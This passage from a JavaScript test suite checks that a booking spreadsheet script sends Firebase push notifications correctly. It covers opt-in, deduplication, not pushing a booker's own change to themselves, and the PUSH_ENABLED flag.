  const pushPost = (notices) => new Function(...Object.keys(ctx), src.replace("PUSH_ENABLED: false", "PUSH_ENABLED: true") + "\nreturn { doPost };")(...Object.values(ctx))
    .doPost({ postData: { contents: JSON.stringify({ action: "sync", idToken: "tBoss", months: [M], notices }) } });
  db.avail[`m1_${M}`].conf = ["03", "05", "09"]; db.avail[`m1_${M}`].avail = ["03", "05", "09", "10"]; resave();
  db.prefs = { m1: { pushToken: "TOKEN-M1", pushAt: "x" } };
  scriptCache.clear(); fcmSent.length = 0;
  let r = pushPost([{ uid: "m1", month: M, day: 9, now: "C", t: 111 }]);
  ok("v7.0 push: the booked person's phone gets one message", r.ok && fcmSent.length === 1 && fcmSent[0].body.message.token === "TOKEN-M1" && /Confirmed/.test(fcmSent[0].body.message.data.body));
  ok("v7.0 push: it is sent with the script owner's sign-in to the project's FCM address", /\/v1\/projects\/starpac-audio\/messages:send$/.test(fcmSent[0].url) && fcmSent[0].auth === "Bearer t");
  r = pushPost([{ uid: "m1", month: M, day: 9, now: "C", t: 111 }]);
  ok("v7.0 push: the same notice sent again is not pushed twice", fcmSent.length === 1);
  fcmSent.length = 0; scriptCache.clear(); db.prefs = {};
  pushPost([{ uid: "m1", month: M, day: 9, now: "C", t: 112 }]);
  ok("v7.0 push: a person who never turned notifications on gets nothing", fcmSent.length === 0);
  db.prefs = { co: { pushToken: "TOKEN-CO" } };
  pushPost([{ uid: "co", month: M, day: 9, now: "C", t: 113 }]);
  ok("v7.0 push: a booker's own change is never pushed to themselves", fcmSent.length === 0);
  const off = post("tBoss", [M], [{ uid: "m1", month: M, day: 9, now: "C", t: 114 }]);
  ok("v7.0 push: nothing is sent while PUSH_ENABLED is false", off.ok && fcmSent.length === 0);
}

console.log(`\n${pass}/${pass + fail} shows Sheet checks passed`); process.exit(fail ? 1 : 0);
